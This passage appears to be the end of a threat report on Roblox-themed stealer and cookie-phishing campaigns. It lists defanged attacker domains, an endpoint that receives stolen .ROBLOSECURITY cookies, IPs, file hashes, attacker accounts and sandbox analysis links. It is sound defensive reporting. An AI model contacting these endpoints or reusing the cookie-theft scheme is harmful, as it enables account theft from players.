| `hxxps://rblxhub[.]cc/api/send-cookie` | endpoint the page's code posts the extracted `.ROBLOSECURITY` value to |
| `hxxps://rbxstudiohelp[.]cc/tool/game-extractor` | "Uncopylocked Games Extractor" page with the same `/api/send-cookie` handler (campaign B) |
| `rblxtool[.]pro` | other domain linked from Ash's videos (not sandboxed) |
| `104.21.8[.]151`, `104.21.67[.]154`, `172.67.139[.]169`, `172.67.177[.]239` | Cloudflare addresses the two contacted domains resolved to (shared hosting; do not block on their own) |

### Files

| File | Hash |
|---|---|
| `Mono.zip` | SHA-256 `35dc40e2e537f2b53f2ec31d9ee502b4ce0c96f3280ef4a8d5edd496c7fb5663` (GitHub release metadata, recorded Nov 29 before the sandbox download) |
| `Mono.zip` (re-upload, 2026-11-29 21:47 UTC) | SHA-256 `f957ecca10df56440df51e5e9b11d28e23a9c3f36662ed7101e89a116746a5d7` |
| `setup_port.exe` (GTA 6 PORT lure) | SHA-256 `e3d24518a487164eeabdaa8f213438638697bfd2eb5b5d0da9e94a1fe2860a9f`, MD5 `403239f6dde626c670f114874c2efa04` |
| `w6IErW.rar` | SHA-256 `78b4bfa6b51ba735dedfe79896f4be474149661c351515ef21cd25a513ae3ba0` (same release; not analyzed) |
| `HOUIDz.exe` | MD5 `dde97257d6e593c1949cfd546926f49d` |
| `DLL\msvcp140.dll` | MD5 `a9ba9f574c532029f72626398082fce4` |
| `DLL\msvcp140_1.dll` | MD5 `7c4f705ccdaca59c6dec944a2a89eed5` |
| `DLL\api-ms-win-core-console-l1-1-0.dll` | MD5 `c2e5d8e082306008f0ecda3e7e0a1d1a` |
| `DLL\api-ms-win-core-console-l1-2-0.dll` | MD5 `c80f59b9139f22c997e0ae627eda8491` |
| `DLL\api-ms-win-core-datetime-l1-1-0.dll` | MD5 `901ed4adafd0d3e4b33dfbcc32d043c1` |
| `DLL\api-ms-win-core-debug-l1-1-0.dll` | MD5 `45b9a8e0158569c5ff60e14aad2662c3` |
| `%TEMP%\cfmepkojgnkahbmgablgdahdomjdppgf.zip` | MD5 `da80845a4f6f2c744e2a619bf777f947` (created in the sandbox) |

The runtime DLLs were not checked against genuine Microsoft files; do not block them by hash alone.

### Accounts

| Platform | Account |
|---|---|
| YouTube | Phantaso `@ardaltunel` (`UCgPA_HKTTXfBnPaTUReiX9g`) |
| GitHub | `SparkGoldsmith` |
| Google Sites | `neoncoree` |
| YouTube | Ash `@lukesss-w2z` |

---

## Sources

Credit to the public platforms whose data this write-up relies on:

- **ANY.RUN**: the Go stealer payload (campaign A)  
  https://app.any.run/tasks/c507c1ff-a58f-425a-ae6c-23bec3b4e346
- **ANY.RUN**: earlier GitHub lure contacting the same server  
  https://app.any.run/tasks/8b1af66c-f658-4c40-a083-f48488d83e86
- **ANY.RUN**: campaign C, `setup_port.exe`  
  https://app.any.run/tasks/40f629c2-ba13-4f17-a5ff-127107f68172
- **ANY.RUN**: `xhardhempus[.]net` phishing page  
  https://app.any.run/tasks/ff3079e3-46be-4c5b-91d5-27e8b3285826
- **ANY.RUN**: status check, `sites.google[.]com/view/neoncoree/`  
  https://app.any.run/tasks/56afb293-42c0-4763-9b16-040169f34685
- **ANY.RUN**: status check, `nole07[.]tattoo`  
  https://app.any.run/tasks/734a2095-093e-4352-a7b5-ed1ab2702fbf
- **ANY.RUN**: status check, `buggergame[.]onl`  
  https://app.any.run/tasks/1560865e-821b-43dc-a005-b64849a6ddba
- **ANY.RUN**: status check, SwissTransfer `setup_port.exe`  
  https://app.any.run/tasks/5e0f1c45-01bd-4173-b9c9-3e278de280b5
- **ANY.RUN**: status check after the abuse report  
  https://app.any.run/tasks/daaf5422-b700-4f90-8151-97463e22ecdb
- **ANY.RUN**: campaign B, `rblxhub[.]cc/game-copier`  
  https://app.any.run/tasks/46385563-fde8-4630-852f-15536a197ebf
- **ANY.RUN**: campaign B, `rblxhub[.]cc` page code and test submission  
  https://app.any.run/tasks/4e1ba5f4-cee1-49b6-8514-ef2bbffe9e17
- **ANY.RUN**: campaign B, `rbxstudiohelp[.]cc`  
  https://app.any.run/tasks/47c41d9c-8448-4dc1-bc06-046d6a0ed324
- **ANY.RUN**: campaign B, `rblxhub[.]cc` other tools  
  https://app.any.run/tasks/85ce4ccf-5ab5-499b-baf9-10c50df00188
- **VirusTotal**: `rblxhub[.]cc` domain detections  
  https://www.virustotal.com/gui/domain/rblxhub.cc
- **RDAP**: registration data for `rblxhub[.]cc`, `rbxstudiohelp[.]cc`, `rblxtool[.]pro`  
  https://rdap.org/
